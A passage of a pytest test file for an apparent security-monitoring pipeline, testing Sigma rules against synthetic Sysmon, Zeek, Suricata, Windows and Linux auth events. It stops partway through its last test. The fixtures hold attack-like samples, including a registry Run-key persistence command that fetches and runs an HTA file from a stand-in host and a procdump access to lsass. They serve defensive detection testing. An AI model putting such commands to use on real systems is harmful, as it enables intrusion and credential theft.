"""
AutoSOC Day 37 Tests — Source-Specific Sigma Mappings, Isolation, Features, and DJ Contract Alignment

Covers Phase 2, Week 6, Day 37 objectives without PostgreSQL dependency:
  - Sysmon EventIDs 10 (ProcessAccess), 11 (FileCreate), 12/13 (Registry)
  - Zeek HTTP, SSL/TLS, and Files (both TSV and JSON, plus conn/ssl/suricata isolation)
  - Suricata EVE alert records and embedded protocol/alert fields
  - Windows Auth (windows_event_log) EventIDs 4624, 4625, and 4648 (including SubjectUserName & ProcessName fixes)
  - Linux Auth (auth) sudo and sshd (including program/service isolation and redaction)
  - Cautious curated Sigma rule additions (positive, negative, missing, malformed)
  - DeterministicFeatureExtractor parity & exclusion preservation across all sources
  - DetectionResultPipelineService + DetectionResultRecord (`rule_metadata` vs `explanation_data`) alignment
  - Non-activation verification for default IngestionService / KafkaIngestionBridge paths
"""

import asyncio
import copy
import inspect
import json
from pathlib import Path
import sys
from typing import Any, Dict, List
from uuid import uuid4

import pytest

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.detection.contracts import DetectionCandidate  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    to_detection_result_dto,
)
from app.detection.results_repository import get_detection_result_by_id  # noqa: E402
from app.detection.schemas import DetectionResult, DetectorTypeEnum  # noqa: E402
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    build_sigma_rule_metadata,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    SigmaUnsupportedRuleError,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.events.features import DeterministicFeatureExtractor  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge  # noqa: E402
from app.events.models import NormalizedEvent  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.schemas import EventFeatures  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from tests.test_day36_detection_results_foundation import (  # noqa: E402
    InMemoryDetectionResultsSession,
)

_RULES_SIGMA_DIR = BACKEND_ROOT / "app" / "detection" / "rules_sigma"
_NORMALIZER = DeterministicEventNormalizer()


def _normalize(source_type: str, raw_payload: str, sensor_id: str = "sensor-day37-01") -> Dict[str, Any]:
    envelope = {
        "ingestion_id": str(uuid4()),
        "source_type": source_type,
        "sensor_id": sensor_id,
        "ingest_time": "2026-12-05T10:15:00.000Z",
        "raw_hash": compute_raw_hash(raw_payload),
        "raw_payload": raw_payload,
    }
    res = _NORMALIZER.normalize_envelope(envelope)
    assert res.event is not None, f"Failed to normalize {source_type}: {res.issues}"
    dumped = res.event.model_dump()
    dumped["normalization_status"] = res.normalization_status.value
    return dumped


def _sysmon_xml(event_id: int, event_data_items: Dict[str, str], computer: str = "wkst-day37.corp.local") -> str:
    data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in event_data_items.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>7001</EventRecordID>"
        "<TimeCreated SystemTime='2026-12-05T10:14:00.000Z'/>"
        f"<Computer>{computer}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def _winsec_xml(event_id: int, event_data_items: Dict[str, str], computer: str = "dc01.corp.local") -> str:
    data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in event_data_items.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Security-Auditing'/>"
        f"<EventID>{event_id}</EventID><EventRecordID>8801</EventRecordID>"
        "<Channel>Security</Channel>"
        "<TimeCreated SystemTime='2026-12-05T10:14:00.000Z'/>"
        f"<Computer>{computer}</Computer></System>"
        f"<EventData>{data_xml}</EventData></Event>"
    )


def test_curated_rules_dir_day37_expansion_and_incompatible_logsources() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    assert report.issues == ()
    assert len(report.rules) >= 9
    rule_ids = {r.metadata.rule_id for r in report.rules}
    assert {
        # Day 36 baseline rules
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005",
        # Day 37 verified rules
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003",
        "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004",
    }.issubset(rule_ids)

    # Incompatible product/service combinations must fail explicitly at load time
    for bad_yaml in (
        "title: Bad Win SSHD\nlogsource:\n  product: windows\n  service: sshd\ndetection:\n  sel:\n    user: root\n  condition: sel\n",
        "title: Bad Linux Sysmon\nlogsource:\n  product: linux\n  service: sysmon\ndetection:\n  sel:\n    EventID: 1\n  condition: sel\n",
        "title: Bad Suricata Files\nlogsource:\n  product: suricata\n  service: files\ndetection:\n  sel:\n    filename: a.exe\n  condition: sel\n",
    ):
        with pytest.raises(SigmaUnsupportedRuleError):
            parse_sigma_rule_yaml(bad_yaml)


def test_sysmon_event_ids_10_11_12_13_mappings_and_isolation() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    curated_engine = SigmaDetectionEngine(report.rules)

    # --- Sysmon EventID 10 (ProcessAccess) ---
    s10_bad = _normalize(
        "sysmon",
        _sysmon_xml(
            10,
            {
                "SourceImage": r"C:\Tools\procdump64.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1410",
                "CallTrace": r"C:\Windows\SYSTEM32\ntdll.dll+9d2a4|UNKNOWN(0x1)",
                "SourceUser": r"CORP\bob",
            },
        ),
    )
    res10 = curated_engine.evaluate_event(s10_bad)
    assert any("T1003.001" in r.mitre_techniques for r in res10)

    # Inline test validating SourceImage, CallTrace, SourceUser, EventID=10
    s10_rule = parse_sigma_rule_yaml(
        "title: Sysmon 10 Unbacked CallTrace\n"
        "logsource:\n  category: process_access\n  product: windows\n  service: sysmon\n"
        "detection:\n  sel:\n    EventID: 10\n    CallTrace|contains: 'UNKNOWN('\n    SourceUser|endswith: 'bob'\n  condition: sel\n"
        "level: high\n"
    )
    assert len(SigmaDetectionEngine([s10_rule]).evaluate_event(s10_bad)) == 1

    # Negative cases for EventID 10: filtered system binary, benign access mask, different TargetImage, missing field
    s10_system = _normalize(
        "sysmon",
        _sysmon_xml(
            10,
            {
                "SourceImage": r"C:\Windows\System32\svchost.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1410",
            },
        ),
    )
    s10_benign_mask = _normalize(
        "sysmon",
        _sysmon_xml(
            10,
            {
                "SourceImage": r"C:\Tools\procmon.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1000",
            },
        ),
    )
    s10_missing = _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\a.exe"}))
    assert curated_engine.evaluate_event(s10_system) == []
    assert curated_engine.evaluate_event(s10_benign_mask) == []
    assert curated_engine.evaluate_event(s10_missing) == []

    # --- Sysmon EventID 11 (FileCreate) + file_extension precedence fix ---
    s11_rule = parse_sigma_rule_yaml(
        "title: Suspicious Script File Creation\n"
        "logsource:\n  category: file_event\n  product: windows\n  service: sysmon\n"
        "detection:\n  sel:\n    EventID: 11\n    Image|endswith: '\\powershell.exe'\n    TargetFilename|endswith: '.ps1'\n    features.file.file_extension: '.ps1'\n  condition: sel\n"
        "level: medium\n"
    )
    s11_engine = SigmaDetectionEngine([s11_rule])
    s11_hit = _normalize(
        "sysmon",
        _sysmon_xml(
            11,
            {
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "TargetFilename": r"C:\Users\Public\stage.ps1",
                "CreationUtcTime": "2026-12-05 10:14:00.000",
                "ProcessId": "4242",
                "User": r"CORP\alice",
            },
        ),
    )
    s11_benign = _normalize(
        "sysmon",
        _sysmon_xml(
            11,
            {
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "TargetFilename": r"C:\Users\alice\notes.txt",
            },
        ),
    )
    s11_missing = _normalize("sysmon", _sysmon_xml(11, {"Image": r"C:\Windows\System32\notepad.exe"}))
    assert len(s11_engine.evaluate_event(s11_hit)) == 1
    assert s11_engine.evaluate_event(s11_benign) == []
    assert s11_engine.evaluate_event(s11_missing) == []

    # Zeek files (`file.create`) must NEVER match Sysmon file_event rule
    zeek_ps1 = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "fuid": "FZ37Iso",
                "log_type": "files",
                "mime_type": "text/plain",
                "filename": "stage.ps1",
            }
        ),
    )
    assert s11_engine.evaluate_event(zeek_ps1) == []

    # --- Sysmon EventID 12 (Registry Create vs Delete) & EventID 13 (Registry SetValue) ---
    s12_add_rule = parse_sigma_rule_yaml(
        "title: Sysmon 12 Registry Add\n"
        "logsource:\n  category: registry_add\n  product: windows\n  service: sysmon\n"
        "detection:\n  sel:\n    EventID: 12\n    EventType: 'CreateKey'\n    TargetObject|contains: '\\Services\\EvilSvc'\n  condition: sel\n"
        "level: medium\n"
    )
    s12_del_rule = parse_sigma_rule_yaml(
        "title: Sysmon 12 Registry Delete\n"
        "logsource:\n  category: registry_delete\n  product: windows\n  service: sysmon\n"
        "detection:\n  sel:\n    EventID: 12\n    EventType: 'DeleteKey'\n    TargetObject|contains: '\\Services\\'\n  condition: sel\n"
        "level: low\n"
    )
    s12_engine = SigmaDetectionEngine([s12_add_rule, s12_del_rule])
    s12_create = _normalize(
        "sysmon",
        _sysmon_xml(
            12,
            {
                "EventType": "CreateKey",
                "Image": r"C:\Windows\System32\reg.exe",
                "TargetObject": r"HKLM\System\CurrentControlSet\Services\EvilSvc",
            },
        ),
    )
    s12_delete = _normalize(
        "sysmon",
        _sysmon_xml(
            12,
            {
                "EventType": "DeleteKey",
                "Image": r"C:\Windows\System32\reg.exe",
                "TargetObject": r"HKLM\System\CurrentControlSet\Services\EvilSvc",
            },
        ),
    )
    add_matches = s12_engine.evaluate_event(s12_create)
    del_matches = s12_engine.evaluate_event(s12_delete)
    assert len(add_matches) == 1 and add_matches[0].source_event_ref.event_type == "registry.create"
    assert len(del_matches) == 1 and del_matches[0].source_event_ref.event_type == "registry.delete"

    # Sysmon EventID 13 positive, negative, missing Details, and redaction check
    s13_bad = _normalize(
        "sysmon",
        _sysmon_xml(
            13,
            {
                "EventType": "SetValue",
                "Image": r"C:\Windows\System32\reg.exe",
                "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater",
                "Details": r"mshta.exe http://evil.invalid/run.hta --token=RegSecret37",
            },
        ),
    )
    s13_res = curated_engine.evaluate_event(s13_bad)
    assert any("T1547.001" in r.mitre_techniques for r in s13_res)
    s13_match = next(r for r in s13_res if "T1547.001" in r.mitre_techniques)
    assert "RegSecret37" not in json.dumps(s13_match.model_dump())

    s13_benign = _normalize(
        "sysmon",
        _sysmon_xml(
            13,
            {
                "EventType": "SetValue",
                "Image": r"C:\Program Files\Vendor\setup.exe",
                "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VendorTray",
                "Details": r"C:\Program Files\Vendor\tray.exe",
            },
        ),
    )
    s13_missing = _normalize(
        "sysmon",
        _sysmon_xml(
            13,
            {
                "EventType": "SetValue",
                "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Empty",
            },
        ),
    )
    assert curated_engine.evaluate_event(s13_benign) == []
    assert curated_engine.evaluate_event(s13_missing) == []


def test_zeek_http_ssl_files_tsv_and_json_mappings_and_isolation() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    curated_engine = SigmaDetectionEngine(report.rules)

    # --- Zeek HTTP (TSV + JSON) ---
    http_tsv = "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\thttp",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tmethod\thost\turi\tuser_agent\tstatus_code",
            "1796465640.0\tZH37Bad\t10.0.1.25\t51234\t93.184.216.34\t80\tGET\tc2-http.example.invalid\t/stage/drop.ps1?token=HttpSecret37\tsqlmap/1.7\t200",
        ]
    )
    http_json = json.dumps(
        {
            "ts": 1796465640.0,
            "uid": "ZH37JsonBad",
            "log_type": "http",
            "id.orig_h": "10.0.1.25",
            "id.orig_p": 51235,
            "id.resp_h": "93.184.216.34",
            "id.resp_p": 80,
            "method": "POST",
            "host": "c2-http.example.invalid",
            "uri": "/upload/loader.hta",
            "user_agent": "Mozilla/5.0",
            "status_code": 200,
        }
    )
    http_host_rule = parse_sigma_rule_yaml(
        "title: Zeek HTTP Host Domain Match\n"
        "logsource:\n  product: zeek\n  service: http\n"
        "detection:\n  sel:\n    host: 'c2-http.example.invalid'\n    status_code: 200\n  condition: sel\n"
        "level: medium\n"
    )
    http_norm_tsv = _normalize("zeek", http_tsv)
    http_norm_json = _normalize("zeek", http_json)
    tsv_res = curated_engine.evaluate_event(http_norm_tsv)
    assert any("T1071.001" in r.mitre_techniques for r in tsv_res)
    assert "HttpSecret37" not in json.dumps([r.model_dump() for r in tsv_res])
    assert any("T1071.001" in r.mitre_techniques for r in curated_engine.evaluate_event(http_norm_json))
    # Verify `host` scoped to Zeek HTTP resolves BOTH TSV source_fields.host and JSON top-level domain
    host_engine = SigmaDetectionEngine([http_host_rule])
    assert len(host_engine.evaluate_event(http_norm_tsv)) == 1
    assert len(host_engine.evaluate_event(http_norm_json)) == 1

    # Negative: benign HTTP GET
    http_benign = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "uid": "ZH37Ok",
                "log_type": "http",
                "id.orig_h": "10.0.1.25",
                "id.resp_h": "93.184.216.34",
                "method": "GET",
                "host": "intranet.corp.local",
                "uri": "/index.html",
                "user_agent": "Mozilla/5.0",
                "status_code": 200,
            }
        ),
    )
    assert curated_engine.evaluate_event(http_benign) == []
    assert host_engine.evaluate_event(http_benign) == []

    # --- Zeek SSL (TSV + JSON) & isolation vs Zeek conn ---
    ssl_rule = parse_sigma_rule_yaml(
        "title: Zeek SSL Weak Cipher and Self-Signed Cert\n"
        "logsource:\n  product: zeek\n  service: ssl\n"
        "detection:\n  sel:\n    version: 'TLSv10'\n    cipher|contains: 'RC4'\n    server_name|endswith: '.example.invalid'\n    validation_status: 'self signed certificate'\n    resumed: false\n    established: true\n  condition: sel\n"
        "level: medium\n"
    )
    conn_rule = parse_sigma_rule_yaml(
        "title: Zeek Conn Same Network Connection Type\n"
        "logsource:\n  product: zeek\n  service: conn\n"
        "detection:\n  sel:\n    DestinationPort: 443\n  condition: sel\n"
        "level: low\n"
    )
    ssl_tsv = "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\tssl",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tversion\tcipher\tserver_name\tresumed\testablished\tvalidation_status",
            "#types\ttime\tstring\taddr\tport\taddr\tport\tstring\tstring\tstring\tbool\tbool\tstring",
            "1796465640.0\tZSSL1\t10.0.1.30\t54000\t93.184.216.34\t443\tTLSv10\tTLS_RSA_WITH_RC4_128_SHA\tc2-tls.example.invalid\tF\tT\tself signed certificate",
        ]
    )
    ssl_json = json.dumps(
        {
            "ts": 1796465640.0,
            "uid": "ZSSL2",
            "log_type": "ssl",
            "id.orig_h": "10.0.1.30",
            "id.orig_p": 54001,
            "id.resp_h": "93.184.216.34",
            "id.resp_p": 443,
            "version": "TLSv10",
            "cipher": "TLS_RSA_WITH_RC4_128_SHA",
            "server_name": "c2-tls.example.invalid",
            "resumed": False,
            "established": True,
            "validation_status": "self signed certificate",
        }
    )
    ssl_benign_tls13 = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "uid": "ZSSLOK",
                "log_type": "ssl",
                "id.orig_h": "10.0.1.30",
                "id.resp_h": "93.184.216.34",
                "id.resp_p": 443,
                "version": "TLSv13",
                "cipher": "TLS_AES_128_GCM_SHA256",
                "server_name": "docs.python.org",
                "resumed": True,
                "established": True,
                "validation_status": "ok",
            }
        ),
    )
    zeek_conn_443 = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "uid": "ZCONN1",
                "log_type": "conn",
                "id.orig_h": "10.0.1.30",
                "id.resp_h": "93.184.216.34",
                "id.resp_p": 443,
                "proto": "tcp",
                "conn_state": "SF",
            }
        ),
    )
    ssl_norm_tsv = _normalize("zeek", ssl_tsv)
    ssl_norm_json = _normalize("zeek", ssl_json)

    ssl_engine = SigmaDetectionEngine([ssl_rule])
    conn_engine = SigmaDetectionEngine([conn_rule])
    assert len(ssl_engine.evaluate_event(ssl_norm_tsv)) == 1
    assert len(ssl_engine.evaluate_event(ssl_norm_json)) == 1
    assert ssl_engine.evaluate_event(ssl_benign_tls13) == []
    # Cross-log isolation on identical `network.connection` event_type
    assert ssl_engine.evaluate_event(zeek_conn_443) == []
    assert conn_engine.evaluate_event(ssl_norm_json) == []
    assert len(conn_engine.evaluate_event(zeek_conn_443)) == 1

    # --- Zeek Files (TSV + JSON) ---
    files_rule = parse_sigma_rule_yaml(
        "title: Zeek Files PE Binary Over HTTP\n"
        "logsource:\n  product: zeek\n  service: files\n"
        "detection:\n  sel:\n    source: 'HTTP'\n    mime_type: 'application/x-dosexec'\n    filename|endswith: '.exe'\n    total_bytes|gte: 1024\n    sha256: '"
        + ("a" * 64)
        + "'\n    features.file.has_hash: true\n  condition: sel\n"
        "level: high\n"
    )
    files_tsv = "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\tfiles",
            "#fields\tts\tfuid\ttx_hosts\trx_hosts\tsource\tmime_type\tfilename\ttotal_bytes\tsha256",
            f"1796465640.0\tFZ37Bin1\t93.184.216.34\t10.0.1.30\tHTTP\tapplication/x-dosexec\tdropper.exe\t8192\t{'a' * 64}",
        ]
    )
    files_json = json.dumps(
        {
            "ts": 1796465640.0,
            "fuid": "FZ37Bin2",
            "log_type": "files",
            "tx_hosts": ["93.184.216.34"],
            "rx_hosts": ["10.0.1.30"],
            "source": "HTTP",
            "mime_type": "application/x-dosexec",
            "filename": "dropper.exe",
            "total_bytes": 8192,
            "sha256": "a" * 64,
        }
    )
    files_benign = _normalize(
        "zeek",
        json.dumps(
            {
                "ts": 1796465640.0,
                "fuid": "FZ37Txt",
                "log_type": "files",
                "source": "HTTP",
                "mime_type": "text/plain",
                "filename": "readme.txt",
                "total_bytes": 120,
            }
        ),
    )
    files_engine = SigmaDetectionEngine([files_rule])
    assert len(files_engine.evaluate_event(_normalize("zeek", files_tsv))) == 1
    assert len(files_engine.evaluate_event(_normalize("zeek", files_json))) == 1
    assert files_engine.evaluate_event(files_benign) == []
    # HTTP rule (2003) must not match Zeek files event (`dropper.exe` matches Zeek files rule 5006)
    files_curated_hits = curated_engine.evaluate_event(_normalize("zeek", files_json))
    assert not any(
        r.detector_id == "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003"
        for r in files_curated_hits
    )


def test_suricata_alert_mappings_edge_cases_and_isolation() -> None:
    sur_rule = parse_sigma_rule_yaml(
        "title: Suricata High Severity Trojan HTTP Beacon Alert\n"
        "logsource:\n  product: suricata\n  service: alert\n"
        "detection:\n  sel:\n    alert.signature_id: 2030999\n    alert.category|contains: 'Trojan'\n    alert.action: 'allowed'\n    app_proto: 'http'\n    http.hostname|endswith: '.example.invalid'\n    DestinationIp|cidr: '198.51.100.0/24'\n    severity|gte: 4\n  condition: sel\n"
        "level: high\n"
        "tags:\n  - attack.command_and_control\n  - attack.t1071.001\n"
    )
    sur_engine = SigmaDetectionEngine([sur_rule])

    sur_hit = _normalize(
        "suricata",
        json.dumps(
            {
                "timestamp": "2026-12-05T10:14:00.000Z",
                "event_type": "alert",
                "host": "ids-edge-01",
                "flow_id": 99112233,
                "src_ip": "10.0.2.15",
                "src_port": 55110,
                "dest_ip": "198.51.100.88",
                "dest_port": 80,
                "proto": "TCP",
                "app_proto": "http",
                "alert": {
                    "action": "allowed",
                    "gid": 1,
                    "signature_id": 2030999,
                    "rev": 3,
                    "signature": "ET MALWARE CobaltStrike HTTP Beacon",
                    "category": "A Network Trojan was Detected",
                    "severity": 1,
                },
                "http": {
                    "hostname": "c2.example.invalid",
                    "url": "/pixel.gif",
                    "http_method": "GET",
                    "status": 200,
                },
            }
        ),
    )
    hits = sur_engine.evaluate_event(sur_hit)
    assert len(hits) == 1
    assert hits[0].mitre_techniques == ["T1071.001"]

    # Negative, missing embedded http/alert subfields, and non-alert Suricata event
    sur_benign = _normalize(
        "suricata",
        json.dumps(
            {
                "timestamp": "2026-12-05T10:14:00.000Z",
                "event_type": "alert",
                "host": "ids-edge-01",
                "src_ip": "10.0.2.15",
                "dest_ip": "198.51.100.88",
                "alert": {"severity": 4, "signature_id": 1001, "signature": "Benign Alert"},
            }
        ),
    )
    sur_malformed_nested = _normalize(
        "suricata",
        json.dumps(
            {
                "timestamp": "2026-12-05T10:14:00.000Z",
                "event_type": "alert",
                "host": "ids-edge-01",
                "src_ip": "10.0.2.15",
                "dest_ip": "198.51.100.88",
                "alert": "malformed-string-alert",
            }
        ),
    )
    sur_flow = _normalize(
        "suricata",
        json.dumps(
            {
                "timestamp": "2026-12-05T10:14:00.000Z",
                "event_type": "flow",
                "host": "ids-edge-01",
                "src_ip": "10.0.2.15",
                "dest_ip": "198.51.100.88",
            }
        ),
    )
    assert sur_engine.evaluate_event(sur_benign) == []
    assert sur_engine.evaluate_event(sur_malformed_nested) == []
    assert sur_engine.evaluate_event(sur_flow) == []


def test_windows_auth_4624_4625_4648_and_linux_sudo_sshd_mappings() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    curated_engine = SigmaDetectionEngine(report.rules)

    # --- Windows Security 4624 (RDP LogonType 10 external) ---
    w4624_rule = parse_sigma_rule_yaml(
        "title: Windows External RDP Logon 4624\n"
        "logsource:\n  product: windows\n  service: security\n"
        "detection:\n  sel:\n    EventID: 4624\n    LogonType: 10\n    logon_type_name: 'remote_interactive'\n    TargetUserName: 'Administrator'\n  filter_internal:\n    IpAddress|cidr: '10.0.0.0/8'\n  condition: sel and not filter_internal\n"
        "level: medium\n"
    )
    w4624_hit = _normalize(
        "windows_event_log",
        _winsec_xml(
            4624,
            {
                "TargetUserName": "Administrator",
                "TargetDomainName": "CORP",
                "LogonType": "10",
                "IpAddress": "198.51.100.44",
                "IpPort": "52010",
                "AuthenticationPackageName": "Negotiate",
            },
        ),
    )
    w4624_internal = _normalize(
        "windows_event_log",
        _winsec_xml(
            4624,
            {
                "TargetUserName": "Administrator",
                "LogonType": "10",
                "IpAddress": "10.10.1.5",
            },
        ),
    )
    assert len(SigmaDetectionEngine([w4624_rule]).evaluate_event(w4624_hit)) == 1
    assert SigmaDetectionEngine([w4624_rule]).evaluate_event(w4624_internal) == []

    # --- Windows Security 4625 (Failed NTLM Logon) ---
    w4625_rule = parse_sigma_rule_yaml(
        "title: Windows Failed Logon Bad Password 4625\n"
        "logsource:\n  product: windows\n  service: security\n"
        "detection:\n  sel:\n    EventID: 4625\n    Status: '0xc000006d'\n    SubStatus: '0xc000006a'\n    WorkstationName|startswith: 'KALI'\n  condition: sel\n"
        "level: medium\n"
    )
    w4625_hit = _normalize(
        "windows_event_log",
        _winsec_xml(
            4625,
            {
                "TargetUserName": "svc_sql",
                "LogonType": "3",
                "Status": "0xc000006d",
                "SubStatus": "0xc000006a",
                "WorkstationName": "KALI-ATTACKER",
                "IpAddress": "198.51.100.99",
            },
        ),
    )
    w4625_missing = _normalize(
        "windows_event_log",
        _winsec_xml(4625, {"TargetUserName": "svc_sql", "IpAddress": "-"}),
    )
    assert len(SigmaDetectionEngine([w4625_rule]).evaluate_event(w4625_hit)) == 1
    assert SigmaDetectionEngine([w4625_rule]).evaluate_event(w4625_missing) == []

    # --- Windows Security 4648 (Explicit Credential Logon: SubjectUserName != TargetUserName, ProcessName preserved) ---
    w4648_rule = parse_sigma_rule_yaml(
        "title: Windows Explicit Credential Logon 4648\n"
        "logsource:\n  product: windows\n  service: security\n"
        "detection:\n  sel:\n    EventID: 4648\n    SubjectUserName: 'alice'\n    TargetUserName: 'DomainAdmin'\n    TargetServerName|startswith: 'dc01'\n    ProcessName|endswith: '\\runas.exe'\n  condition: sel\n"
        "level: high\n"
    )
    w4648_hit = _normalize(
        "windows_event_log",
        _winsec_xml(
            4648,
            {
                "SubjectUserName": "alice",
                "SubjectDomainName": "CORP",
                "TargetUserName": "DomainAdmin",
                "TargetDomainName": "CORP",
                "TargetServerName": "dc01.corp.local",
                "ProcessName": r"C:\Windows\System32\runas.exe",
                "IpAddress": "10.0.1.77",
            },
        ),
    )
    w4648_diff_caller = _normalize(
        "windows_event_log",
        _winsec_xml(
            4648,
            {
                "SubjectUserName": "DomainAdmin",
                "TargetUserName": "DomainAdmin",
                "TargetServerName": "dc01.corp.local",
                "ProcessName": r"C:\Windows\System32\runas.exe",
            },
        ),
    )
    w4648_engine = SigmaDetectionEngine([w4648_rule])
    assert len(w4648_engine.evaluate_event(w4648_hit)) == 1
    # Proves SubjectUserName no longer falsely resolves to TargetUserName ('DomainAdmin')!
    assert w4648_engine.evaluate_event(w4648_diff_caller) == []

    # --- Linux Auth: sudo ---
    sudo_hit = _normalize(
        "auth",
        "2026-12-05T10:14:00Z app01 sudo[4112]: alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c id --token=SudoSecret37",
    )
    sudo_other_target = _normalize(
        "auth",
        "2026-12-05T10:14:00Z app01 sudo[4113]: root : TTY=pts/0 ; PWD=/tmp ; USER=nobody ; COMMAND=/bin/bash -c whoami",
    )
    sudo_benign = _normalize(
        "auth",
        "2026-12-05T10:14:00Z app01 sudo[4114]: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx",
    )
    sudo_res = curated_engine.evaluate_event(sudo_hit)
    assert any("T1548.003" in r.mitre_techniques for r in sudo_res)
    assert "SudoSecret37" not in json.dumps([r.model_dump() for r in sudo_res])
    # Proves `target_user: 'root'` does NOT falsely match actor `user='root'` when USER=nobody
    assert curated_engine.evaluate_event(sudo_other_target) == []
    assert curated_engine.evaluate_event(sudo_benign) == []

    # --- Linux Auth: sshd (and strict sudo/sshd/Windows cross-isolation) ---
    sshd_rule = parse_sigma_rule_yaml(
        "title: Linux SSHD External Invalid User Failure\n"
        "logsource:\n  product: linux\n  service: sshd\n"
        "detection:\n  sel:\n    program: 'sshd'\n    action: ['failed', 'invalid_user']\n    invalid_user: true\n    auth_method: 'password'\n  filter_local:\n    SourceIp|cidr: '10.0.0.0/8'\n  condition: sel and not filter_local\n"
        "level: medium\n"
    )
    sshd_hit = _normalize(
        "auth",
        "2026-12-05T10:14:00Z ssh-gw-01 sshd[9021]: Failed password for invalid user oracle from 198.51.100.77 port 44321 ssh2",
    )
    sshd_accepted = _normalize(
        "auth",
        "2026-12-05T10:14:00Z ssh-gw-01 sshd[9022]: Accepted publickey for alice from 10.0.0.9 port 51234 ssh2",
    )
    sshd_engine = SigmaDetectionEngine([sshd_rule])
    assert len(sshd_engine.evaluate_event(sshd_hit)) == 1
    assert sshd_engine.evaluate_event(sshd_accepted) == []
    assert curated_engine.evaluate_event(sshd_accepted) == []
    # Cross-source / service isolation
    assert sshd_engine.evaluate_event(sudo_hit) == []
    assert sshd_engine.evaluate_event(w4625_hit) == []
    assert w4648_engine.evaluate_event(sudo_hit) == []


def test_feature_preservation_and_dj_persistence_contract_alignment() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    extractor = DeterministicFeatureExtractor()
    sigma_engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    pipeline_svc = DetectionResultPipelineService(
        feature_extractor=extractor,
        detector=sigma_engine,
    )

    # 1. Verify DeterministicFeatureExtractor parity & exclusions on expanded sources
    samples = [
        _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\a.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"})),
        _normalize("sysmon", _sysmon_xml(11, {"Image": r"C:\Windows\System32\cmd.exe", "TargetFilename": r"C:\Temp\drop.vbs"})),
        _normalize("sysmon", _sysmon_xml(12, {"EventType": "CreateKey", "TargetObject": r"HKLM\Software\Test"})),
        _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\X", "Details": "powershell.exe"})),
        _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "H1", "log_type": "http", "method": "GET", "host": "evil.example.invalid", "uri": "/a.ps1"})),
        _normalize("zeek", json.dumps({"ts": 1796465640.0, "uid": "S1", "log_type": "ssl", "server_name": "tls.example.invalid", "resumed": False})),
        _normalize("zeek", json.dumps({"ts": 1796465640.0, "fuid": "F1", "log_type": "files", "filename": "x.dll"})),
